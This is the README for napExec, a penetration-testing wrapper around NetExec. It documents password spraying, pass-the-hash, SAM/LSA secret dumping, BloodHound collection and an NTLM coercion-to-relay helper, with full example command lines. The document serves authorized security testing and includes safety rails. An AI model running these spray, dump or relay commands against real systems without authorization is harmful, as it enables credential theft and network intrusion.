# napExec

**A NetExec (`nxc`) automation orchestrator.** napExec runs a phased set of
checks across every protocol, validates credentials *safely*, and aggregates
**what actually worked** — valid logins, local-admin access, vulnerability
signals, and loot — into clean, report-ready output (console, JSON, CSV,
Markdown, HTML).

> napExec is an **independent** wrapper built *on top of* NetExec. It is not
> affiliated with or endorsed by the NetExec project. It shells out to the
> `nxc` binary you already have installed. **Use it only against systems you
> are explicitly authorized to test.**

---

## Why

On an internal you fire dozens of near-identical `nxc` commands and it's easy
to miss a finding simply because you didn't get to that check on that host.
napExec runs the matrix for you and surfaces the wins first.

Design principles:

- **Reads NetExec's own results** — parses `nxc` output *and* (optionally)
  enriches from NetExec's SQLite workspace DB (`~/.nxc/`). It never re-implements
  NetExec; it orchestrates it.
- **Safe by default** — a lockout governor checks the domain password policy
  before any multi-password spray, and loud/destructive checks are opt-in.
- **Never auto-exploits** — vulnerability checks are *detection only*
  (e.g. Zerologon is flagged, never fired).
- **The report is the point** — ranked findings, admin access highlighted,
  exportable straight into your engagement notes.

## Install

```bash
pip install -r requirements.txt     # PyYAML, rich
pip install .                       # installs the `napexec` command
# NetExec itself must be installed and on PATH (or pass --nxc-path):
#   pipx install netexec
```

## Usage

```bash
# Preview exactly what would run (no execution) — always start here:
napexec -t examples/targets.txt -u jdoe -p 'Winter2025!' -d corp.local --dc-ip 10.10.10.10 --dry-run

# Quick auth/admin check across all services — prints to screen, writes no files:
napexec -t targets.txt -u jdoe -p 'Winter2025!' -d corp.local --quick

# Unauthenticated enumeration only:
napexec -t 10.10.10.0/24 --phases enum -o engagement-out

# Validate creds + authenticated enumeration:
napexec -t targets.txt -u users.txt -p 'Winter2025!' -d corp.local --dc-ip 10.10.10.10

# Pass-the-hash:
napexec -t targets.txt -u Administrator -H <NThash> --local-auth

# Enable the LOUD phase (vuln detection + secrets dumping), opt-in:
napexec -t targets.txt -u jdoe -p 'Winter2025!' -d corp.local --active
```

List what the plan will do:

```bash
napexec --list-phases
```

## Phases

| Phase | Needs creds | Loud | What it does |
| --- | --- | --- | --- |
| `enum` | no | no | Host/null/guest/RID enum, pass-pol, relay-list, anon LDAP, AS-REP (no pre-auth) |
| `spray` | yes | no | Validate creds across SMB/WinRM/MSSQL/RDP/SSH/FTP/WMI/LDAP |
| `enum-auth` | yes | no | Shares, users, groups, GPP, LAPS, ADCS, delegation, roasting |
| `active` | opt-in | **yes** | Vuln *detection* (zerologon, nopac, ms17-010, coerce_plus…), SAM/LSA dump |

Default run = all non-active phases. Add `--active` to include the loud phase.

## Safety rails

- **Lockout governor** — before a multi-password spray, napExec runs
  `--pass-pol`, parses the lockout threshold, and refuses to exceed a safe
  budget. Override with `--force` (you own the consequences) or cap with
  `--max-passwords`. A single password/hash is always allowed.
- **Scope** — only the targets you pass are ever sent to `nxc`; napExec never
  expands scope on its own.
- **Detection, not exploitation** — the `active` phase flags vulnerabilities;
  it does not run exploits.

## Output

Reports land in `-o/--output` (default `napexec-out/`):

- `napexec_report.json` — full structured results (feed your own tooling)
- `napexec_report.csv` — credential × host × protocol × admin matrix
- `napexec_report.md` — ranked Markdown for your notes
- `napexec_report.html` — self-contained HTML summary

## BloodHound (`--bloodhound` / `napexec-bloodhound`)

Collect BloodHound data via nxc right after the authenticated phases and drop
the ZIP in your report dir:

```bash
napexec -t targets.txt -u jdoe -p 'Winter2025!' -d corp.local --dc-ip 10.10.10.10 \
    --bloodhound

# or standalone, with optional auto-ingest into BloodHound CE:
napexec-bloodhound --dc dc01.corp.local -u jdoe -p 'Winter2025!' -d corp.local \
    --dns-server 10.10.10.10 -o engagement-out \
    --bh-url https://bloodhound.local --bh-token-id <id> --bh-token-key <key>
```

The BHCE upload is **experimental** (its signed API can change between
releases); if it fails it tells you to import the ZIP manually — collection
itself is unaffected.

## Coercion → relay (`napexec-relay`)

> **Active exploitation**, not detection. This relays captured authentication.
> Authorized testing only, and keep your listener + relay targets in scope.
> Always `--dry-run` first.

Stands up Impacket's `ntlmrelayx` and fires NetExec's `coerce_plus` at a target
so the coerced auth lands on your relay:

```bash
# SMB relay to signing-disabled hosts (use the relay_targets.txt from the enum phase)
napexec-relay -l 10.10.14.7 --relay-targets relay_targets.txt \
    --coerce-target 10.10.10.5 -u jdoe -p 'Winter2025!' -d corp.local --dry-run

# LDAP relay for RBCD, coerce a member server
napexec-relay -l 10.10.14.7 --relay-mode ldap --ldap-target ldaps://dc01.corp.local \
    --delegate-access --coerce-target 10.10.10.20 -u jdoe -p 'Winter2025!' -d corp.local
```

It launches `ntlmrelayx`, waits `--delay` seconds, triggers the coercion
(`--coerce-repeat` to re-fire), then leaves the relay running until Ctrl-C.

## Customizing checks

The entire plan lives in `napexec/checks.yaml` — add, remove, or reorder checks
and pass your own file with `--checks my_plan.yaml`. Each check is just an `nxc`
protocol plus extra args, tagged with a `kind` that tells napExec how to read
the output (`login`, `enum`, `loot`, `vuln`, `dump`).

## Project layout

```
napexec/
  cli.py          CLI + phase orchestration
  config.py       check-plan loader
  checks.yaml     the default check plan (edit this)
  runner.py       nxc subprocess runner + output parser
  nxcdb.py        defensive reader for NetExec's SQLite DBs
  safety.py       lockout governor + scope handling
  aggregator.py   merge results into ranked findings
  report.py       console / JSON / CSV / Markdown / HTML
  relay.py        coercion -> ntlmrelayx helper (napexec-relay)
  bloodhound.py   BloodHound collection + BHCE ingest (napexec-bloodhound)
  models.py       dataclasses
tests/            pytest suite
.github/workflows/ci.yml   lint + test + build
```

## Roadmap ideas

- [x] Use discovered valid creds to drive per-host auth checks
- [x] Coercion→relay helper (stand up `ntlmrelayx`, trigger `coerce_plus`)
- [x] BloodHound collection + optional BHCE ingest
- [ ] Resume/merge across runs from the nxc workspace DB
- [ ] Per-host cred targeting (only hit hosts where a cred is known valid)

## Legal

For authorized security testing only. You are responsible for staying in scope
and in compliance with all applicable laws and your rules of engagement.
Credit and respect upstream: https://github.com/Pennyw0rth/NetExec
